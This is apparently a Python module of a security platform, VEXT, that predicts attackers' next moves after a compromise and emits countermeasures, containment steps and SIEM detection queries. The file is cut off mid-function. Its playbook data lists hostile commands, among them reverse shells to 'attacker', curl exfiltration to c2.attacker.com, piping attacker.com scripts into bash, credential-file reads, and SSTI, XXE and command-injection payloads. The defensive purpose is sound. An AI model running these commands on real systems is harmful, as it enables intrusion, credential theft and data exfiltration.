"""
Autonomous Incident Response Engine — Offensive knowledge flipped defensive.

When a SOC detects an intrusion, VEXT simulates what the attacker will do next
because VEXT IS an attacker. It knows the decision tree, the common pivots,
the data exfiltration patterns.

"The attacker got shell on webserver-03. What are their likely next moves?"

VEXT answers with:
1. Predicted attacker actions (ordered by likelihood)
2. Defensive countermeasures for each action
3. Network containment recommendations
4. Evidence preservation guidance
5. Real-time monitoring queries (for SIEM/EDR)

This flips VEXT from pure offense to offense+defense in one platform.
Nobody else does this.
"""

from __future__ import annotations

import json
import logging
import time
import uuid
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# MITRE ATT&CK decision trees
# ---------------------------------------------------------------------------

# For each initial access type, what are the most likely next moves?
# Based on real-world TTPs and VEXT's own attack agent behavior.
ATTACKER_PLAYBOOKS: Dict[str, List[Dict[str, Any]]] = {
    "shell_access": [
        {
            "action": "Enumerate system info",
            "commands": ["whoami", "id", "uname -a", "cat /etc/os-release", "hostname"],
            "mitre": "T1082",
            "probability": 0.95,
            "time_window_seconds": 30,
            "detection": "Process monitoring for rapid system enumeration commands",
        },
        {
            "action": "Search for credentials",
            "commands": ["cat /etc/shadow", "find / -name '*.env'", "grep -r 'password' /etc/", "cat ~/.ssh/id_rsa", "env | grep -i key"],
            "mitre": "T1552",
            "probability": 0.90,
            "time_window_seconds": 120,
            "detection": "File access monitoring on credential stores (.env, .ssh, shadow)",
        },
        {
            "action": "Establish persistence",
            "commands": ["crontab -e", "echo 'backdoor' >> ~/.bashrc", "ssh-keygen", "useradd"],
            "mitre": "T1053",
            "probability": 0.75,
            "time_window_seconds": 300,
            "detection": "Monitor crontab changes, .bashrc modifications, new user creation",
        },
        {
            "action": "Network reconnaissance",
            "commands": ["ifconfig", "ip addr", "netstat -tlnp", "cat /etc/hosts", "nmap -sn internal_subnet"],
            "mitre": "T1049",
            "probability": 0.85,
            "time_window_seconds": 180,
            "detection": "Network scanning activity from compromised host",
        },
        {
            "action": "Lateral movement",
            "commands": ["ssh internal_host", "scp payload internal_host:", "curl http://internal_api"],
            "mitre": "T1021",
            "probability": 0.70,
            "time_window_seconds": 600,
            "detection": "Unexpected SSH/HTTP connections from compromised host to internal services",
        },
        {
            "action": "Data exfiltration",
            "commands": ["tar czf /tmp/data.tar.gz /sensitive/", "curl -X POST https://c2.attacker.com -d @data"],
            "mitre": "T1041",
            "probability": 0.60,
            "time_window_seconds": 900,
            "detection": "Large outbound data transfers, connections to unknown external IPs",
        },
    ],

    "sql_injection": [
        {
            "action": "Database enumeration",
            "commands": ["UNION SELECT table_name FROM information_schema.tables", "SELECT @@version"],
            "mitre": "T1213",
            "probability": 0.95,
            "time_window_seconds": 60,
            "detection": "Database audit logging — unusual information_schema queries",
        },
        {
            "action": "Credential extraction",
            "commands": ["UNION SELECT username,password FROM users", "SELECT * FROM credentials"],
            "mitre": "T1555",
            "probability": 0.90,
            "time_window_seconds": 120,
            "detection": "Database audit logging — bulk SELECT on user/credential tables",
        },
        {
            "action": "Privilege escalation via DB",
            "commands": ["UPDATE users SET role='admin'", "INSERT INTO admins"],
            "mitre": "T1548",
            "probability": 0.50,
            "time_window_seconds": 300,
            "detection": "Database audit logging — UPDATE/INSERT on privilege tables",
        },
        {
            "action": "File system access via DB",
            "commands": ["LOAD_FILE('/etc/passwd')", "INTO OUTFILE '/var/www/shell.php'"],
            "mitre": "T1005",
            "probability": 0.40,
            "time_window_seconds": 300,
            "detection": "Database file operation attempts — LOAD_FILE, INTO OUTFILE",
        },
        {
            "action": "OS command execution via DB",
            "commands": ["xp_cmdshell 'whoami'", "SELECT sys_exec('id')"],
            "mitre": "T1059",
            "probability": 0.30,
            "time_window_seconds": 600,
            "detection": "Database procedure calls — xp_cmdshell, sys_exec, COPY FROM PROGRAM",
        },
    ],

    "web_shell": [
        {
            "action": "Execute system commands",
            "commands": ["?cmd=id", "?cmd=ls%20-la", "?cmd=cat%20/etc/passwd"],
            "mitre": "T1059",
            "probability": 0.95,
            "time_window_seconds": 30,
            "detection": "Web server process spawning child processes (sh, bash, cmd.exe)",
        },
        {
            "action": "Download additional tools",
            "commands": ["wget http://attacker.com/nc", "curl http://attacker.com/linpeas.sh | bash"],
            "mitre": "T1105",
            "probability": 0.80,
            "time_window_seconds": 120,
            "detection": "Outbound HTTP from web server to unknown IPs, wget/curl child processes",
        },
        {
            "action": "Reverse shell establishment",
            "commands": ["bash -i >& /dev/tcp/attacker/4444 0>&1", "nc -e /bin/sh attacker 4444"],
            "mitre": "T1059",
            "probability": 0.75,
            "time_window_seconds": 180,
            "detection": "Outbound TCP connections on unusual ports from web server",
        },
    ],

    "credential_theft": [
        {
            "action": "Test credentials on other services",
            "commands": ["Login attempts on admin panels", "SSH with stolen creds", "API calls with stolen tokens"],
            "mitre": "T1078",
            "probability": 0.90,
            "time_window_seconds": 300,
            "detection": "Authentication events from unusual source IPs, credential stuffing patterns",
        },
        {
            "action": "Access cloud resources",
            "commands": ["aws sts get-caller-identity", "aws s3 ls", "az login"],
            "mitre": "T1078.004",
            "probability": 0.70,
            "time_window_seconds": 600,
            "detection": "Cloud audit logs — API calls from unfamiliar IPs/user agents",
        },
        {
            "action": "Pivot to internal services",
            "commands": ["curl internal-api with stolen token", "SSH to internal hosts"],
            "mitre": "T1021",
            "probability": 0.65,
            "time_window_seconds": 600,
            "detection": "Internal authentication from external-facing compromised service",
        },
    ],

    "ssrf": [
        {
            "action": "Cloud metadata extraction",
            "commands": ["http://169.254.169.254/latest/meta-data/", "IMDSv2 token request"],
            "mitre": "T1552.005",
            "probability": 0.90,
            "time_window_seconds": 60,
            "detection": "HTTP requests to metadata IP (169.254.169.254) from application",
        },
        {
            "action": "Internal service scanning",
            "commands": ["Probe 10.0.0.0/8 range", "Probe internal DNS names"],
            "mitre": "T1046",
            "probability": 0.80,
            "time_window_seconds": 300,
            "detection": "Application making requests to RFC1918 addresses, high request volume",
        },
        {
            "action": "Internal API exploitation",
            "commands": ["Access internal admin APIs", "Redis/Elasticsearch/Consul queries"],
            "mitre": "T1210",
            "probability": 0.60,
            "time_window_seconds": 600,
            "detection": "Application making requests to internal service ports (6379, 9200, 8500)",
        },
    ],

    "xxe": [
        {
            "action": "Read local files via XXE",
            "commands": [
                '<!ENTITY xxe SYSTEM "file:///etc/passwd">',
                '<!ENTITY xxe SYSTEM "file:///etc/shadow">',
                '<!ENTITY xxe SYSTEM "file:///proc/self/environ">',
            ],
            "mitre": "T1005",
            "probability": 0.95,
            "time_window_seconds": 30,
            "detection": "XML parser accessing local files — monitor file reads from web app process",
        },
        {
            "action": "SSRF via XXE",
            "commands": [
                '<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">',
                '<!ENTITY xxe SYSTEM "http://internal-api:8080/admin">',
            ],
            "mitre": "T1552.005",
            "probability": 0.85,
            "time_window_seconds": 60,
            "detection": "XML parser making HTTP requests to internal or metadata IPs",
        },
        {
            "action": "Exfiltrate data via out-of-band XXE",
            "commands": [
                '<!ENTITY xxe SYSTEM "http://attacker.com/?data=file:///etc/passwd">',
                "Parameter entity + external DTD exfiltration",
            ],
            "mitre": "T1041",
            "probability": 0.70,
            "time_window_seconds": 120,
            "detection": "Outbound HTTP from XML parser process to unknown external hosts",
        },
        {
            "action": "Denial of service via entity expansion",
            "commands": ["Billion laughs attack (nested entity expansion)", "Recursive entity definitions"],
            "mitre": "T1499",
            "probability": 0.40,
            "time_window_seconds": 30,
            "detection": "Excessive memory/CPU usage from XML parsing — monitor web app resource consumption",
        },
    ],

    "ssti": [
        {
            "action": "Enumerate template engine and sandbox",
            "commands": [
                "{{7*7}}", "${7*7}", "<%= 7*7 %>",
                "{{config}}", "{{self.__class__.__mro__}}",
            ],
            "mitre": "T1082",
            "probability": 0.95,
            "time_window_seconds": 30,
            "detection": "Template syntax in HTTP parameters — WAF rules for {{, ${, <%=",
        },
        {
            "action": "Read environment variables and configuration",
            "commands": [
                "{{config.items()}}", "{{settings.SECRET_KEY}}",
                "{{request.environ}}", "${T(java.lang.System).getenv()}",
            ],
            "mitre": "T1552",
            "probability": 0.90,
            "time_window_seconds": 60,
            "detection": "Application returning config/env values in responses",
        },
        {
            "action": "Achieve remote code execution via template engine",
            "commands": [
                "{{''.__class__.__mro__[2].__subclasses__()}}",
                "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                "${Runtime.getRuntime().exec('id')}",
            ],
            "mitre": "T1059",
            "probability": 0.80,
            "time_window_seconds": 120,
            "detection": "Web app process spawning child processes (python/java executing OS commands)",
        },
        {
            "action": "Establish reverse shell from template injection",
            "commands": [
                "os.popen('bash -i >& /dev/tcp/attacker/4444 0>&1')",
                "Runtime.exec('bash -c {echo,BASE64}|{base64,-d}|{bash,-i}')",
            ],
            "mitre": "T1059",
            "probability": 0.60,
            "time_window_seconds": 300,
            "detection": "Outbound TCP on unusual ports from web application host",
        },
    ],

    "race_condition": [
        {
            "action": "Exploit TOCTOU for duplicate resource creation",
            "commands": [
                "Send N parallel requests to create/redeem same resource",
                "Concurrent coupon redemption / balance transfer",
            ],
            "mitre": "T1499",
            "probability": 0.90,
            "time_window_seconds": 10,
            "detection": "Burst of identical requests from same session within milliseconds",
        },
        {
            "action": "Bypass rate limits via race condition",
            "commands": [
                "Send N requests simultaneously before rate limit counter updates",
                "Concurrent password attempts bypassing lockout",
            ],
            "mitre": "T1110",
            "probability": 0.80,
            "time_window_seconds": 30,
            "detection": "Multiple authentication attempts from same IP/session within sub-second window",
        },
        {
            "action": "Double-spend or balance manipulation",
            "commands": [
                "Concurrent withdrawal requests exceeding balance",
                "Parallel order placement with insufficient stock",
            ],
            "mitre": "T1565",
            "probability": 0.70,
            "time_window_seconds": 10,
            "detection": "Negative balance or oversold inventory — database integrity constraint violations",
        },
    ],

    "jwt_bypass": [
        {
            "action": "Algorithm confusion attack",
            "commands": [
                "Change alg header from RS256 to HS256",
                "Sign with public key as HMAC secret",
                "Set alg to 'none' and strip signature",
            ],
            "mitre": "T1550",
            "probability": 0.85,
            "time_window_seconds": 60,
            "detection": "JWT validation accepting unexpected algorithms — log alg header in auth middleware",
        },
        {
            "action": "Forge tokens with leaked/weak signing key",
            "commands": [
                "Brute-force weak HMAC secret (jwt-cracker)",
                "Use leaked secret from config/env exposure",
                "Create admin-level tokens with forged claims",
            ],
            "mitre": "T1078",
            "probability": 0.80,
            "time_window_seconds": 120,
            "detection": "JWT tokens with unexpected claims or issuance time — validate iss, iat, exp strictly",
        },
        {
            "action": "Privilege escalation via claim manipulation",
            "commands": [
                "Modify role claim from 'user' to 'admin'",
                "Change user_id claim to target account",
                "Add admin scope to JWT",
            ],
            "mitre": "T1548",
            "probability": 0.90,
            "time_window_seconds": 30,
            "detection": "Role/privilege changes without corresponding admin action in audit log",
        },
        {
            "action": "Token reuse and replay attacks",
            "commands": [
                "Reuse expired tokens if expiry not checked",
                "Replay tokens across different services",
                "Use refresh token after session invalidation",
            ],
            "mitre": "T1550",
            "probability": 0.70,
            "time_window_seconds": 300,
            "detection": "Expired or revoked tokens being accepted — check token blacklist/revocation",
        },
    ],

    "os_command_injection": [
        {
            "action": "Execute reconnaissance commands",
            "commands": [
                "; id", "| whoami", "`uname -a`", "$(cat /etc/passwd)",
                "&& ifconfig", "|| netstat -tlnp",
            ],
            "mitre": "T1082",
            "probability": 0.95,
            "time_window_seconds": 30,
            "detection": "Shell metacharacters in HTTP parameters — WAF rules for ;, |, `, $(), &&",
        },
        {
            "action": "Download and execute payload",
            "commands": [
                "; wget http://attacker.com/shell.sh -O /tmp/shell.sh && bash /tmp/shell.sh",
                "| curl http://attacker.com/payload | sh",
                "; python3 -c 'import socket,subprocess;...'",
            ],
            "mitre": "T1105",
            "probability": 0.85,
            "time_window_seconds": 120,
            "detection": "Web server process spawning wget/curl/python — monitor child process creation",
        },
        {
            "action": "Establish reverse shell",
            "commands": [
                "; bash -i >& /dev/tcp/attacker/4444 0>&1",
                "| nc -e /bin/sh attacker 4444",
                "; python3 -c 'import socket,pty;...'",
            ],
            "mitre": "T1059",
            "probability": 0.80,
            "time_window_seconds": 180,
            "detection": "Outbound TCP on non-standard ports from web server process",
        },
        {
            "action": "Read sensitive files",
            "commands": [
                "; cat /etc/shadow", "| cat /proc/self/environ",
                "; cat /var/www/.env", "| find / -name '*.key' -exec cat {} +",
            ],
            "mitre": "T1005",
            "probability": 0.90,
            "time_window_seconds": 60,
            "detection": "Process reading sensitive files that web app should not access",
        },
        {
            "action": "Modify system for persistence",
            "commands": [
                "; echo '* * * * * /tmp/backdoor.sh' | crontab -",
                "; useradd -m -s /bin/bash backdoor",
                "; echo 'ssh-rsa AAAA...' >> /root/.ssh/authorized_keys",
            ],
            "mitre": "T1053",
            "probability": 0.65,
            "time_window_seconds": 300,
            "detection": "Crontab changes, new user creation, SSH key additions from web process",
        },
    ],
}


# ---------------------------------------------------------------------------
# Response data structures
# ---------------------------------------------------------------------------

@dataclass
class PredictedAction:
    """A predicted attacker action."""
    action_id: str = ""
    action: str = ""
    mitre_technique: str = ""
    probability: float = 0.0
    time_window_seconds: float = 0.0        # Expected time until this action
    commands: List[str] = field(default_factory=list)
    countermeasure: str = ""
    detection_query: str = ""               # SIEM/EDR query to detect this
    prevention_rule: str = ""               # Firewall/WAF rule to block this

    def __post_init__(self):
        if not self.action_id:
            self.action_id = f"pred-{uuid.uuid4().hex[:8]}"


@dataclass
class ContainmentPlan:
    """Network containment recommendations."""
    immediate_actions: List[str] = field(default_factory=list)    # Do RIGHT NOW
    short_term_actions: List[str] = field(default_factory=list)   # Within 15 minutes
    investigation_tasks: List[str] = field(default_factory=list)  # Evidence gathering
    communication: List[str] = field(default_factory=list)        # Who to notify


@dataclass
class IncidentResponse:
    """Complete incident response recommendation."""
    response_id: str = ""
    incident_type: str = ""                 # shell_access, sql_injection, etc.
    compromised_asset: str = ""
    severity: str = ""                      # CRITICAL, HIGH, MEDIUM
    predicted_actions: List[PredictedAction] = field(default_factory=list)
    containment: ContainmentPlan = field(default_factory=ContainmentPlan)
    evidence_preservation: List[str] = field(default_factory=list)
    timeline_estimate: str = ""             # "Attacker likely to reach data in 15-30 minutes"
    generated_at: float = 0.0

    def __post_init__(self):
        if not self.response_id:
            self.response_id = f"ir-{uuid.uuid4().hex[:12]}"
        if not self.generated_at:
            self.generated_at = time.time()


# ---------------------------------------------------------------------------
# Incident Response Engine
# ---------------------------------------------------------------------------

class IncidentResponseEngine:
    """
    Generates incident response recommendations by simulating attacker behavior.

    VEXT knows what attackers do next because VEXT IS an attacker.
    This is the offensive→defensive knowledge transfer.
    """

    def __init__(self, llm_provider=None, intelligence_network=None):
        self._llm = llm_provider
        self._intelligence = intelligence_network

    async def analyze_incident(
        self,
        incident_type: str,
        compromised_asset: str,
        known_details: Dict[str, Any] = None,
        infrastructure_context: Dict[str, Any] = None,
    ) -> IncidentResponse:
        """
        Analyze an incident and generate response recommendations.

        Args:
            incident_type: Type of compromise (shell_access, sql_injection, etc.)
            compromised_asset: What was compromised (hostname, service, endpoint)
            known_details: What we know so far (logs, alerts, IOCs)
            infrastructure_context: Network topology, connected services, etc.
        """
        response = IncidentResponse(
            incident_type=incident_type,
            compromised_asset=compromised_asset,
            severity=self._assess_severity(incident_type, known_details or {}),
        )

        # Step 1: Predict attacker's next moves
        playbook = ATTACKER_PLAYBOOKS.get(incident_type, ATTACKER_PLAYBOOKS.get("shell_access", []))
        for step in playbook:
            pred = PredictedAction(
                action=step["action"],
                mitre_technique=step["mitre"],
                probability=step["probability"],
                time_window_seconds=step["time_window_seconds"],
                commands=step["commands"],
                countermeasure=self._generate_countermeasure(step, compromised_asset),
                detection_query=self._generate_detection_query(step, compromised_asset),
                prevention_rule=self._generate_prevention_rule(step, compromised_asset),
            )
            response.predicted_actions.append(pred)

        # Step 2: Generate containment plan
        response.containment = self._generate_containment(
            incident_type, compromised_asset, infrastructure_context or {},
        )

        # Step 3: Evidence preservation
        response.evidence_preservation = self._generate_evidence_plan(
            incident_type, compromised_asset,
        )

        # Step 4: Timeline estimate
        if playbook:
            critical_actions = [s for s in playbook if s["probability"] > 0.7]
            if critical_actions:
                max_window = max(s["time_window_seconds"] for s in critical_actions)
                response.timeline_estimate = (
                    f"High-probability attacker actions expected within {max_window // 60} minutes. "
                    f"Data exfiltration risk within {max_window // 60 + 15} minutes if uncontained."
                )

        # Step 5: LLM-enhanced analysis (if available)
        if self._llm:
            response = await self._enhance_with_llm(response, known_details or {}, infrastructure_context or {})

        return response

    def generate_monitoring_rules(
        self,
        incident_type: str,
        compromised_asset: str,
        siem_type: str = "generic",
    ) -> List[Dict[str, Any]]:
        """
        Generate SIEM/EDR monitoring rules for ongoing detection.

        Returns rules in a format compatible with common SIEMs.
        """
        rules = []
        playbook = ATTACKER_PLAYBOOKS.get(incident_type, [])

        for step in playbook:
            rule = {
                "name": f"VEXT-IR: {step['action']} from {compromised_asset}",
                "description": f"Detect attacker action: {step['action']} (MITRE {step['mitre']})",
                "severity": "HIGH" if step["probability"] > 0.7 else "MEDIUM",
                "mitre_technique": step["mitre"],
                "time_window": step["time_window_seconds"],
            }

            if siem_type == "splunk":
                rule["query"] = self._splunk_query(step, compromised_asset)
            elif siem_type == "elastic":
                rule["query"] = self._elastic_query(step, compromised_asset)
            else:
                rule["query"] = self._generic_query(step, compromised_asset)

            rules.append(rule)

        return rules

    # -----------------------------------------------------------------------
    # Internal helpers
    # -----------------------------------------------------------------------

    def _assess_severity(self, incident_type: str, details: Dict[str, Any]) -> str:
        """
        Assess incident severity based on incident type and contextual details.

        Considers:
        - Incident type (shell = CRITICAL, injection = HIGH, etc.)
        - Data sensitivity indicators in details
        - Lateral movement indicators
        - Whether the asset is internet-facing or internal
        """
        critical_types = {
            "shell_access", "web_shell", "rce", "os_command_injection",
            "container_escape", "supply_chain_compromise",
        }
        high_types = {
            "sql_injection", "credential_theft", "ssrf", "xxe",
            "ssti", "deserialization", "jwt_bypass", "race_condition",
        }
        medium_types = {
            "xss_stored", "csrf", "idor", "open_redirect",
            "information_disclosure", "path_traversal",
        }

        # Base severity from incident type
        if incident_type in critical_types:
            severity = "CRITICAL"
        elif incident_type in high_types:
            severity = "HIGH"
        elif incident_type in medium_types:
            severity = "MEDIUM"
        else:
            severity = "MEDIUM"

        # Escalate based on details context
        if details:
            # Data sensitivity escalation
            sensitive_keywords = {"pii", "phi", "credit_card", "ssn", "medical", "financial", "pci"}
            detail_str = json.dumps(details).lower()
            if any(kw in detail_str for kw in sensitive_keywords):
                if severity == "HIGH":
                    severity = "CRITICAL"
                elif severity == "MEDIUM":
                    severity = "HIGH"

            # Lateral movement indicator
            if details.get("lateral_movement") or details.get("pivot_detected"):
                if severity != "CRITICAL":
                    severity = "CRITICAL"

            # Internet-facing asset escalation
            if details.get("internet_facing", False) and severity == "MEDIUM":
                severity = "HIGH"

        return severity

    def _generate_countermeasure(self, step: Dict[str, Any], asset: str) -> str:
        """Generate countermeasure for a predicted action."""
        countermeasures = {
            "T1082": f"Monitor process execution on {asset} — alert on system enumeration commands",
            "T1552": f"Rotate all credentials accessible from {asset} immediately",
            "T1053": f"Monitor crontab and startup scripts on {asset} for modifications",
            "T1049": f"Block network scanning from {asset} — restrict outbound to known services only",
            "T1021": f"Block SSH/RDP from {asset} to internal hosts. Reset network ACLs.",
            "T1041": f"Block all outbound HTTP/HTTPS from {asset} except to known endpoints",
            "T1213": "Enable database audit logging. Alert on information_schema queries.",
            "T1555": "Rotate database passwords. Enable row-level access logging.",
            "T1548": "Lock database write permissions. Enable change detection.",
            "T1005": "Disable LOAD_FILE and INTO OUTFILE. Restrict secure_file_priv.",
            "T1059": "Kill web server process on compromised host. Redeploy from clean image.",
            "T1105": "Block outbound connections from web servers to internet.",
            "T1078": "Force password reset on all accounts. Enable MFA. Invalidate sessions.",
            "T1078.004": "Rotate cloud credentials. Review IAM policies. Enable CloudTrail.",
            "T1046": "Restrict outbound from application to only required internal services.",
            "T1210": "Network segment internal services. Require authentication for all APIs.",
            "T1552.005": "Enable IMDSv2 with token requirement. Block metadata IP from app.",
        }
        return countermeasures.get(step["mitre"], f"Investigate and contain based on {step['mitre']}")

    def _generate_detection_query(self, step: Dict[str, Any], asset: str) -> str:
        """Generate a generic detection query."""
        return step.get("detection", f"Monitor for {step['action']} from {asset}")

    def _generate_prevention_rule(self, step: Dict[str, Any], asset: str) -> str:
        """Generate a firewall/WAF prevention rule."""
        rules = {
            "T1041": f"BLOCK outbound TCP from {asset} to 0.0.0.0/0 EXCEPT established connections",
            "T1021": f"BLOCK TCP 22,3389,5985 from {asset} to internal_subnet",
            "T1049": f"BLOCK ICMP and TCP SYN scans from {asset}",
            "T1105": f"BLOCK outbound HTTP/HTTPS from {asset} to non-allowlisted IPs",
            "T1082": f"ALERT on rapid system enumeration commands from {asset} (whoami, id, uname in <30s)",
            "T1552": f"DENY read access to credential stores (.env, .ssh, /etc/shadow) from {asset} processes",
            "T1053": f"DENY crontab/at modifications and startup script changes from {asset}",
            "T1213": f"DENY information_schema and system catalog queries from application user on {asset}",
            "T1555": f"DENY bulk SELECT on user/credential tables from {asset}; enable row-level logging",
            "T1548": f"DENY UPDATE/INSERT/GRANT on privilege tables from application user on {asset}",
            "T1005": f"DENY LOAD_FILE, INTO OUTFILE, COPY FROM PROGRAM on database server for {asset}",
            "T1059": f"DENY shell process spawning from web server process on {asset} (httpd/nginx -> sh/bash)",
            "T1078": f"ENFORCE MFA and rate-limit authentication attempts; lock accounts after 5 failures on {asset}",
            "T1078.004": f"RESTRICT cloud API calls from {asset} IP; require MFA for IAM actions",
            "T1046": f"BLOCK port scanning traffic from {asset}; rate-limit new connections to 10/s",
            "T1210": f"BLOCK access to internal service ports (6379,9200,8500,27017) from {asset}",
            "T1552.005": f"BLOCK HTTP requests to 169.254.169.254 from {asset}; enforce IMDSv2 with hop limit 1",
        }
        return rules.get(step["mitre"], f"MONITOR and ALERT on activity matching {step['mitre']} from {asset}")

    def _generate_containment(
        self,
        incident_type: str,
        asset: str,
        infra: Dict[str, Any],
    ) -> ContainmentPlan:
        """Generate containment plan."""
        plan = ContainmentPlan()

        # Immediate (do NOW)
        plan.immediate_actions = [
            f"Isolate {asset} — block all non-essential network traffic",
            f"Capture memory dump of {asset} before any changes",
            "Alert SOC team and incident commander",
        ]

        if incident_type in ("shell_access", "web_shell", "rce"):
            plan.immediate_actions.extend([
                f"Block ALL outbound connections from {asset}",
                "Do NOT restart the service — preserve forensic evidence",
                "Check for lateral movement to connected services",
            ])
        elif incident_type == "sql_injection":
            plan.immediate_actions.extend([
                "Enable maximum database audit logging",
                "Rotate database credentials",
                "Check for data exfiltration in query logs",
            ])
        elif incident_type == "credential_theft":
            plan.immediate_actions.extend([
                "Force password reset for all compromised accounts",
                "Invalidate all active sessions",
                "Enable MFA if not already active",
            ])

        # Short-term (within 15 minutes)
        plan.short_term_actions = [
            "Review access logs for the last 24 hours on compromised asset",
            "Check for persistence mechanisms (crontabs, startup scripts, new users)",
            "Scan connected services for indicators of lateral movement",
            "Preserve all relevant logs (web server, database, auth, network)",
            "Check for unauthorized data access or exfiltration",
        ]

        # Investigation tasks
        plan.investigation_tasks = [
            f"Determine initial access vector — how did attacker reach {asset}?",
            "Build timeline of attacker actions from log analysis",
            "Identify all compromised credentials and systems",
            "Assess data breach scope — what was accessed/exfiltrated?",
            "Check for similar vulnerabilities on related systems",
        ]

        # Communication
        plan.communication = [
            "Notify incident commander and CISO",
            "Brief security team on containment status",
            "Prepare customer/stakeholder notification if data breach confirmed",
            "Document all actions taken for post-incident review",
        ]

        return plan

    def _generate_evidence_plan(self, incident_type: str, asset: str) -> List[str]:
        """Generate evidence preservation guidance."""
        return [
            f"Capture full memory dump of {asset} (use LiME for Linux, WinPmem for Windows)",
            f"Snapshot disk image of {asset} before any remediation",
            f"Export all logs: access logs, auth logs, database audit logs, network flows",
            f"Capture running processes: ps aux, netstat -tlnp, lsof -i",
            "Preserve WAF/IDS/IPS logs showing attack traffic",
            "Export network packet captures (PCAP) from last 24 hours",
            "Document all remediation actions with timestamps",
            "Hash all evidence files (SHA-256) and maintain chain of custody",
        ]

    # Technique-specific SIEM query templates (15+ MITRE techniques)
    _SPLUNK_TEMPLATES: Dict[str, str] = {
        "T1082": 'index=security host="{asset}" (CommandLine="*whoami*" OR CommandLine="*uname*" OR CommandLine="*hostname*" OR CommandLine="*systeminfo*") | stats count by CommandLine, user, src_ip',
        "T1552": 'index=security host="{asset}" (CommandLine="*cat /etc/shadow*" OR CommandLine="*.env*" OR CommandLine="*id_rsa*" OR CommandLine="*password*" OR TargetFilename="*.pem" OR TargetFilename="*.key") | stats count by CommandLine, TargetFilename, user',
        "T1053": 'index=security host="{asset}" (CommandLine="*crontab*" OR CommandLine="*.bashrc*" OR CommandLine="*systemctl enable*" OR CommandLine="*at *" OR EventCode=4698) | stats count by CommandLine, user',
        "T1049": 'index=security host="{asset}" (CommandLine="*netstat*" OR CommandLine="*nmap*" OR CommandLine="*ip addr*" OR CommandLine="*ifconfig*" OR CommandLine="*arp -a*") | stats count by CommandLine, dest_ip',
        "T1021": 'index=security (src_ip="{asset}" OR src="{asset}") (dest_port=22 OR dest_port=3389 OR dest_port=5985) action=allowed | stats count by dest_ip, dest_port, user',
        "T1041": 'index=network src_ip="{asset}" action=allowed bytes_out>1000000 | stats sum(bytes_out) as total_exfil by dest_ip, dest_port | sort -total_exfil',
        "T1213": 'index=database host="{asset}" (query="*information_schema*" OR query="*pg_catalog*" OR query="*SHOW TABLES*" OR query="*@@version*") | stats count by query, src_ip, db_user',
        "T1555": 'index=database host="{asset}" (query="*password*" OR query="*credential*" OR query="*secret*" OR query="*token*") (query="*SELECT*" OR query="*UNION*") | stats count by query, db_user',
        "T1548": 'index=database host="{asset}" (query="*UPDATE*users*role*" OR query="*INSERT*admin*" OR query="*GRANT*") | stats count by query, db_user',
        "T1005": 'index=database host="{asset}" (query="*LOAD_FILE*" OR query="*INTO OUTFILE*" OR query="*INTO DUMPFILE*" OR query="*COPY*FROM PROGRAM*") | stats count by query, db_user',
        "T1059": 'index=security host="{asset}" (ParentImage="*httpd*" OR ParentImage="*nginx*" OR ParentImage="*apache*" OR ParentImage="*w3wp*") (CommandLine="*sh*" OR CommandLine="*bash*" OR CommandLine="*cmd*" OR CommandLine="*powershell*") | stats count by ParentImage, CommandLine',
        "T1105": 'index=security host="{asset}" (CommandLine="*wget*" OR CommandLine="*curl*" OR CommandLine="*certutil*" OR CommandLine="*bitsadmin*") | stats count by CommandLine, dest_ip',
        "T1078": 'index=security EventCode=4624 (src_ip!="{asset}") user=* | stats count dc(src_ip) as unique_sources by user | where unique_sources > 3',
        "T1078.004": 'index=cloud (src_ip="{asset}" OR userIdentity.sourceIPAddress="{asset}") (eventName="AssumeRole" OR eventName="GetCallerIdentity" OR eventName="ListBuckets") | stats count by eventName, userIdentity.arn',
        "T1046": 'index=network src_ip="{asset}" | stats dc(dest_port) as port_count dc(dest_ip) as ip_count by src_ip | where port_count > 20 OR ip_count > 10',
        "T1210": 'index=network src_ip="{asset}" (dest_port=6379 OR dest_port=9200 OR dest_port=8500 OR dest_port=27017 OR dest_port=5432) | stats count by dest_ip, dest_port',
        "T1552.005": 'index=network src_ip="{asset}" dest_ip="169.254.169.254" | stats count by http_uri, http_method',
    }

    _ELASTIC_TEMPLATES: Dict[str, Dict[str, Any]] = {
        "T1082": {"query": {"bool": {"must": [{"match": {"host.name": "{asset}"}}, {"bool": {"should": [{"wildcard": {"process.command_line": "*whoami*"}}, {"wildcard": {"process.command_line": "*uname*"}}, {"wildcard": {"process.command_line": "*hostname*"}}]}}]}}},
        "T1552": {"query": {"bool": {"must": [{"match": {"host.name": "{asset}"}}, {"bool": {"should": [{"wildcard": {"file.path": "*.env*"}}, {"wildcard": {"file.path": "*shadow*"}}, {"wildcard": {"file.path": "*id_rsa*"}}, {"wildcard": {"process.command_line": "*password*"}}]}}]}}},
        "T1053": {"query": {"bool": {"must": [{"match": {"host.name": "{asset}"}}, {"bool": {"should": [{"wildcard": {"process.command_line": "*crontab*"}}, {"wildcard": {"process.command_line": "*.bashrc*"}}, {"match": {"event.code": "4698"}}]}}]}}},
        "T1049": {"query": {"bool": {"must": [{"match": {"host.name": "{asset}"}}, {"bool": {"should": [{"wildcard": {"process.command_line": "*netstat*"}}, {"wildcard": {"process.command_line": "*nmap*"}}, {"wildcard": {"process.command_line": "*arp*"}}]}}]}}},
        "T1021": {"query": {"bool": {"must": [{"match": {"source.ip": "{asset}"}}, {"terms": {"destination.port": [22, 3389, 5985]}}]}}},
        "T1041": {"query": {"bool": {"must": [{"match": {"source.ip": "{asset}"}}, {"range": {"network.bytes": {"gte": 1000000}}}]}}},
        "T1059": {"query": {"bool": {"must": [{"match": {"host.name": "{asset}"}}, {"wildcard": {"process.parent.executable": "*http*"}}, {"bool": {"should": [{"wildcard": {"process.name": "*sh*"}}, {"wildcard": {"process.name": "*bash*"}}]}}]}}},
        "T1105": {"query": {"bool": {"must": [{"match": {"host.name": "{asset}"}}, {"bool": {"should": [{"wildcard": {"process.command_line": "*wget*"}}, {"wildcard": {"process.command_line": "*curl*"}}]}}]}}},
        "T1078": {"query": {"bool": {"must": [{"match": {"event.category": "authentication"}}, {"bool": {"must_not": [{"match": {"source.ip": "{asset}"}}]}}]}}},
        "T1046": {"query": {"bool": {"must": [{"match": {"source.ip": "{asset}"}}, {"match": {"event.category": "network"}}]}}},
    }

    def _splunk_query(self, step: Dict[str, Any], asset: str) -> str:
        """Generate Splunk SPL query with technique-specific templates."""
        mitre = step.get("mitre", "")
        template = self._SPLUNK_TEMPLATES.get(mitre)
        if template:
